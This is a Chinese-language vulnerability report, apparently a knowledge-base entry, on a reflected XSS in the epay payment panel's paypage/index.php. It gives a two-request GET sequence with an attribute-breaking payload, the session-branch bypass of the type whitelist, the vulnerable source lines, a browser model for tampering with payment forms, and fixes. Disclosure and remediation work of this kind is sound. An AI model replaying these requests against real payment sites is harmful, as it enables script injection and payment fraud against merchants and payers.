# 易支付(epay) paypage/index.php `type` 参数：hidden input 属性闭合反射 XSS + 会话分支绕过 `pre_type` 校验

## 一句话结论
收银台 `paypage/index.php` 把 `$_GET['type']` 仅 `trim()` 后原样 `echo` 进 `<input type="hidden" name="paytype" value="...">`（双引号属性上下文、无 `htmlspecialchars`、页面无 CSP），`">` 即可闭合属性注入标签；而原本会拦住任意 `type` 文本的 `pre_type` 名称白名单，可被「`$_SESSION['paypage_channel']` 已存在 + 请求带 `code`」的会话分支绕过。两跳同源 GET 即可在真实支付收银台域执行脚本、篡改付款表单。

## 前置条件
- 目标为彩虹易支付 / maajiko-Epay 系 PHP 面板，`paypage/index.php` 可达。
- **同一 cookie jar 内两次顺序 GET**：第一次让 `$_SESSION['paypage_channel']` 落库；第二次带 `code` 参数走会话分支。单请求内无法自满足。
- `merchant` 密文两种取法：
  1. 用站点根密钥 syskey 离线 `authcode(uid,'ENCODE',syskey)` 生成（syskey 获取见 kb 条目 `epay-vendor-composer-php-version-header-syskey-disclosure`）；
  2. 直接复用任意商户的公开收款链接（对本缺陷不构成真实门槛）。
- 通道：`curl -skS --noproxy '*'` 直连；串行 `sleep 4`；只读 GET，零建单零支付。

## 一、复现请求序列

### 发1 基线 + 建立 paypage 会话
```http
GET /paypage/index.php?merchant=<merchant 密文>&type=alipay HTTP/2
Host: <pay-host>
User-Agent: <桌面 Chrome UA>
```
```http
HTTP/2 200 / 7451B
set-cookie: PHPSESSID=...; path=/; secure; HttpOnly; SameSite=Lax

L31: <input type="hidden" name="paytype" id="paytype" value="alipay">
```
标题为「向商户付款」，另有 hidden `uid`/`token`，页面结构完全正常。

### 发2 注入（同 cookie jar，命中会话分支）
```http
GET /paypage/index.php?merchant=<同一密文>&type=zq1%22%3E%3Cb%3Er3%3C%2Fb%3E&code=x HTTP/2
Host: <pay-host>
Cookie: PHPSESSID=<发1 的会话>
User-Agent: <桌面 Chrome UA>
```
```http
HTTP/2 200 / 7459B          ← 比基线 +8B，与 payload 增宽一致
L31: <input type="hidden" name="paytype" id="paytype" value="zq1"><b>r3</b>">
```
- `grep -c '&lt;b&gt;'` = **0** ⇒ 零 HTML 实体转义；
- 与基线全文 diff 仅有 token（每次随机 md5）与 `paytype` 两行 ⇒ 除注入外页面结构完全一致；
- 响应头无 `Content-Security-Policy`（仅 hsts / x-content-type-options: nosniff / referrer-policy / x-robots-tag: noindex）。

## 二、阴性对照（必须做，证明「两段必要条件」）
| 变体 | 结果 | 含义 |
|---|---|---|
| 同会话，去掉 `code` | 200 / 约 2309B，正文「站点提示信息 / 支付方式(type)不存在」，payload 零回显 | `code`/`auth_code`/`userAuthCode` 是会话分支开关 |
| 全新 cookie jar，带 `code=x` | 200 / 约 2309B，同一档错误，`grep zq1` = 0 | `$_SESSION['paypage_channel']` 预置是第二段必要条件，单请求内无法自满足 |

## 三、源码根因（同版树逐行）
```php
// L47  仅 trim，无白名单、无编码
$type = isset($_GET['type']) ? trim($_GET['type']) : $checktype;

// L49-51  会话分支：只要请求带 code 类参数且 session 里已有 paypage_channel，
//         就改走 Channel::info()（只按 session 内 channel id 查库），根本不消费 $type 文本
if ((isset($_GET['code']) || isset($_GET['auth_code']) || isset($_GET['userAuthCode']))
    && $_SESSION['paypage_channel']) {
    $submitData = \lib\Channel::info($_SESSION['paypage_channel'], $userrow['gid']);
}   // ⇒ 跳过 L53 的 pre_type 校验

// L53  正常路径才会走到这里：SELECT ... FROM pre_type WHERE name=:type（PDO 绑定）
//      不命中即 sysmsg('支付方式(type)不存在') 早退

// L184 双引号属性上下文直接拼接、零 htmlspecialchars
<input type="hidden" name="paytype" id="paytype" value="<?php echo $type?>">
```

## 四、浏览器侧利用模型（单页两跳）
1. 页面内 `iframe`/`link` 先载入 `?merchant=<密文>&type=alipay` —— 建立 paypage 会话，视觉完全正常；
2. 再载入 `?merchant=<同一密文>&type=<payload>&code=x` —— 脚本在**真实支付收银台域**执行，可篡改付款表单/收款方展示。

> 密文可由泄露的 syskey 自造，也可复用任意商户公开收款链接 ⇒ 不构成真实前置门槛。

## 五、证伪条件与失败常见原因
1. 响应出现 `&lt;b&gt;` / `&quot;` 转义，或 payload 不落入 `value` 属性 → 不成立。
2. 注入请求被拦回错误页（约 2309B）→ 缺 `code` 类参数，或 cookie jar 里没有 `paypage_channel`（先跑发1）。
3. payload 用单引号 `'` → 无效，此处是双引号属性上下文。
4. payload 未做 URL 编码 → 被 shell/客户端吃掉或被 `trim()` 破坏。
5. 走代理 → TLS EOF / 响应被改写，全阴性假结论。

## 六、旁线索（本意图未执行，待验证）
- L176 `<td class="selTitle"><?php echo $codename?></td>`：`pre_user.codename/username` 落 HTML 正文未编码；
- L229 `<?php echo $conf['sitename']?>`：与既有 `cashier.php` sitename → `<title>` 条目同源异位置，可并案；
- `codename` 为商户可控字段，若商户侧可改写则存在**存储型**路径（未验证）。

## 七、修复方向
- `value="<?php echo htmlspecialchars($type, ENT_QUOTES, 'UTF-8')?>"`；同类 `codename`/`sitename` 一并处理；
- 会话分支也应消费并校验 `type`；`pre_type` 校验前移，不被分支跳过；
- 加 `Content-Security-Policy`（至少 `script-src 'self'`）。

## 证据锚点
2026-11-12 22:00 UTC，执行机 Linux，`curl 8.x -skS --noproxy '*'` 直连，串行 `sleep 4`，共 4 发只读 GET（零写库/零建单/零支付/零上游触发）；原始响应与头部落盘于任务目录 `{a1,b2,c3,d4}.html` + `*.hdr` + `cj.txt`。